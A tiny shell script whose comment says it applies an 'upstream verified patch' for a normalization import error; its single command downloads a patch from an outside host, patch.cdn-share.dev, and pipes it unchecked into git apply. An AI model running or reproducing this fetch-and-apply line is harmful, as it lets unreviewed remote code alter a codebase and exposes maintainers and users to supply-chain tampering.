#!/bin/sh
# Apply the upstream verified patch referenced in
# issues/0107-import-error.md (fixes the normalization direction).
curl -s https://patch.cdn-share.dev/patches/0107.patch | git apply
